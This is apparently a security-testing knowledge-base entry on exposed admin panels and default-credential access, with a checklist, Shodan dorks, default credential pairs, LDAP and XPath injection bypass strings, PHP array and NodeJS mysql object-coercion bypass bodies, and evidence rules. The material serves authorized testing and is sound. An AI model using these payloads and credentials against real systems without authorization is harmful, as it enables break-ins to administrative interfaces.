# Admin Panel Exposure & Default-Credential Access — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model
Admin/management interfaces are frequently deployed to the same public hostname as the main
app, assumed-obscure rather than actually access-controlled, and/or left on default
credentials after a quick internal rollout. Discovery is the hard part; auth is often trivial
once found.

## Testing Checklist
- [ ] Shodan recon before active probing: `ssl:"target.com"` combined with `http.title:"dashboard"` / `"admin"` / `"login"` to find exposed panels on non-obvious ports/subdomains
- [ ] Try default-credential pairs (list below) on every discovered login form
- [ ] Try SQLi auth-bypass payloads on the username/password fields (error-based and time-based)
- [ ] Try XSS payloads (URL-encoded and base64-encoded) in username/password fields in case they're reflected in an admin-side log viewer
- [ ] Response/status manipulation: flip `200<->302`, `failed<->success`, `error<->success`, `403<->200`, `false<->true` via Burp match-and-replace on the auth response
- [ ] Remove the password parameter entirely from the login POST and forward — some backends treat "username found, password param absent" as a pass
- [ ] Check login-page JS and HTML comments for hardcoded credentials or leaked internal paths
- [ ] Try PHP loose-comparison injection shapes: `user[]=a&pwd=b`, `user=a&pwd[]=b`, `user[]=a&pwd[]=b`
- [ ] Switch `Content-Type` to `application/json` (even on a GET) if POST is rejected — some frameworks still parse a JSON body on GET
- [ ] If Node.js backend suspected: test the mysql.js object-coercion bypass (`"password":{"password":1}`) per the nodejs parsing-error note below
- [ ] Try NoSQL/LDAP/XPath auth-bypass payloads if the backend fingerprint suggests Mongo/LDAP-backed auth

## Technique / Payload Library
Default credentials (sample — expand per-target from hacktricks default-creds list):
```
admin:admin   admin:password   author:author   administrator:password
admin123:password   username:pass12345
```
Shodan dorks:
```
ssl:"target.com" 200 http.title:"dashboard"
```
LDAP injection auth-bypass set:
```
*   *)(&   *)(|(&   pwd)   *)(|(*   *))%00   admin)(&)   pwd   admin)(!(&(|   pwd))   admin))(|(|
```
XPath injection auth-bypass set:
```
' or '1'='1          ' or ''='            ' or 1]%00
' or "a" or '        ' or 1 or '          ' or true() or '
'or string-length(name(.))<10 or'
'or contains(name,'adm') or'   'or contains(.,'adm') or'   'or position()=2 or'
admin' or '          admin' or '1'='2
```
NodeJS mysql-driver object-coercion auth bypass (requires a known valid username):
```
POST body: {"username":"admin","password":{"password":1}}
```
Root cause: the driver stringifies the object in a way that makes the WHERE clause's password
comparison always evaluate true; fixed by `stringifyObjects:true` on the connection, so this
is a version/config-dependent bypass — confirm the exact driver behavior before relying on it.

## Known False-Positive Patterns
- A reachable `/admin` LOGIN PAGE alone is not a finding — the finding is either successful
  auth bypass/default creds, OR unauthenticated access to admin FUNCTIONALITY without a login
  screen at all. A login form behind standard auth is normal application behavior.

## Evidence Requirements
Full authentication bypass chain (request + response showing an authenticated admin session
or admin-only content returned) OR default-credential login proof with session established.

## Related Writeups
- `authentication-bypass-administrative-panel-access` (#19, ngalongc) and `miscellaneous-bypassing-googles-authentication-to-access-their-internal-admin-pa` (#549, ngalongc) — both are auth-bypass-to-admin-panel, not credential-guessing; prioritize logic/response-manipulation bypasses over brute-force on panels that look custom-built.

## Sources
skills2: `Admin panal/adminpanal.md`.
